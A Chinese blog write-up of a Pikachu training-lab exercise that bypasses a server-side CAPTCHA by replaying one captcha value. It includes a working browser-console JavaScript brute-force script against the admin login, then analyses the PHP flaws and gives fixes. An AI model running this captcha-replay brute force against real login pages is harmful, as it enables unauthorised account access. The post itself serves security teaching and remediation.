---
title: Pikachu 验证码绕过（on server）
date: 2026-11-04 17:50:00
tags:
  - Pikachu
  - 验证码
  - 暴力破解
  - Session
categories:
  - 网络渗透
  - Pikachu实验
---

## 名词解析

- **HTTP 请求**：你点提交，浏览器把填的内容打包发给服务器。你填的内容就是 POST，挂在地址栏上，服务器返回的内容叫 GET。
- **Cookie、Session**：Cookie 存在你的浏览器里，是你的编号、手牌；Session 存在服务器上，浏览器只拿一个编号去认领对应的内容。

验证码从生成到被复用的六步时间线：

{% asset_img 01-vcode-timeline.png %}
*图 1　验证码从生成到被复用的六步*

## 流程

### 1. F12 → Application → 查看 Cookies

{% asset_img 05-cookie-vcode.jpeg %}
*图 2　Cookie 里躺着明文的验证码答案*

发现验证码的答案被明文写进 Cookie 发回前端。

在 username 填 admin，密码随便填，填验证码，点一次 Login，密码错误后，浏览器就会整页重载；新页面里那张验证码图片也会被重新请求，服务器顺手把验证码换掉。但第二次按原来的验证码提交时，码确实已经过期了，所以看到「验证码输入错误」。

| 动作 | 具体做什么 | 你在看什么 |
|---|---|---|
| ① 先立判据 | 故意填一个乱码当验证码，点提交 | 记住服务器那句「验证码输入错误哦！」。它存在，说明服务器确实在校验；没有这句，就是另一回事 |
| ② 先把请求固定住 | 用抓包工具（BP）把请求拦下来，不发出去；<br>或者用 F12 控制台的 `fetch` 发送请求，因为这种方式不会让页面重载 | 目的是不让那张图被重新请求，让服务器手里那个码保持不变 |
| ③ 重放 | 同一个码，改密码，连发 8 次 | 服务器有没有第二次说出「验证码输入错误」 |

### 2. 在 F12 的控制台（console）写脚本

执行脚本：

```javascript
(async () => {
  const vc = 'pifd3y';
  const list = ['123456','000000','abc123','admin','password','12345678','qwerty','111111'];
  for (let i = 0; i < list.length; i++) {
    const r = await fetch(location.pathname, {
      // fetch 是「在页面后台发一个请求」，页面不重新加载
      method: 'POST',     // 用 POST，和点 Login 一样
      headers: {'Content-Type':'application/x-www-form-urlencoded'},
      body: new URLSearchParams({username:'admin', password:list[i], vcode:vc, submit:'Login'})
    });
    const t = await r.text();
    if (t.includes('验证码输入错误')) { console.log('码失效了，刷新页面重新看图再来'); return; }
    console.log('第' + (i+1) + '次  ' + vc + ' / ' + list[i] + '  →  ' + (t.includes('login success') ? '✓ 正确' : '✗ 密码错'));
  }
})();
```

把「点按钮」换成了「发请求」，所以绕过了「提交就换码」这个副作用。

结果：

{% asset_img 04-console-8-attempts.jpeg %}
*图 3　同一个验证码连发 8 次请求*

- 同一个验证码被用了 **8 次**，服务端一次都没要求更换，也未销毁，8 行输出里，从头到尾没有一行提示「验证码错误」。
- 每次请求都走完了「验证码校验 → 查数据库」流程，不是被拦掉的。

**==》密码就是 `123456`**

## 分析码源

源码文件：`E:\phpstudy_pro\WWW\pikachu\vul\burteforce\bf_server.php`

服务器执行 `showvcode.php` 生成的那张图，验证码是这样来的：

{% asset_img 02-showvcode-source.jpeg %}
*图 4　showvcode.php 源码*

打开 session，前端随机生成 6 位，存进 Session。

**漏洞 1**：服务端将验证码字符串以明文 COOKIE 的方式给了前端。

验证码的校验：

{% asset_img 03-check-source.png %}
*图 5　登录处对验证码的校验*

**漏洞 2**：验证码校验完后并没有销毁。

## 修改码源

### 1. 校验完立刻销毁

```php
// 改后
if (strtolower($_POST['vcode']) !== strtolower($_SESSION['vcode'])) {
    unset($_SESSION['vcode']);                       // 错了也销毁，防止无限猜码
    $html .= "<p class='notice'>验证码输入错误哦！</p>";
}else{
    unset($_SESSION['vcode']);                       // 通过立刻销毁：一码一用
    // ……其余登录逻辑不变
}
```

### 2. 把答案明文发给浏览器，必须删

```php
setcookie('bf[vcode]', $_SESSION['vcode']);
```

### 3. 加失败计数

```php
// 登录失败的分支里
$_SESSION['bf_fail'] = ($_SESSION['bf_fail'] ?? 0) + 1;
if ($_SESSION['bf_fail'] >= 5) {
    $html .= "<p class='notice'>失败次数过多，请 10 分钟后再试</p>";
    // 实际项目里这里应该记录 IP + 时间，锁定 10 分钟
}
```

> 本文实验仅在自己的本地 Pikachu 靶场中进行。
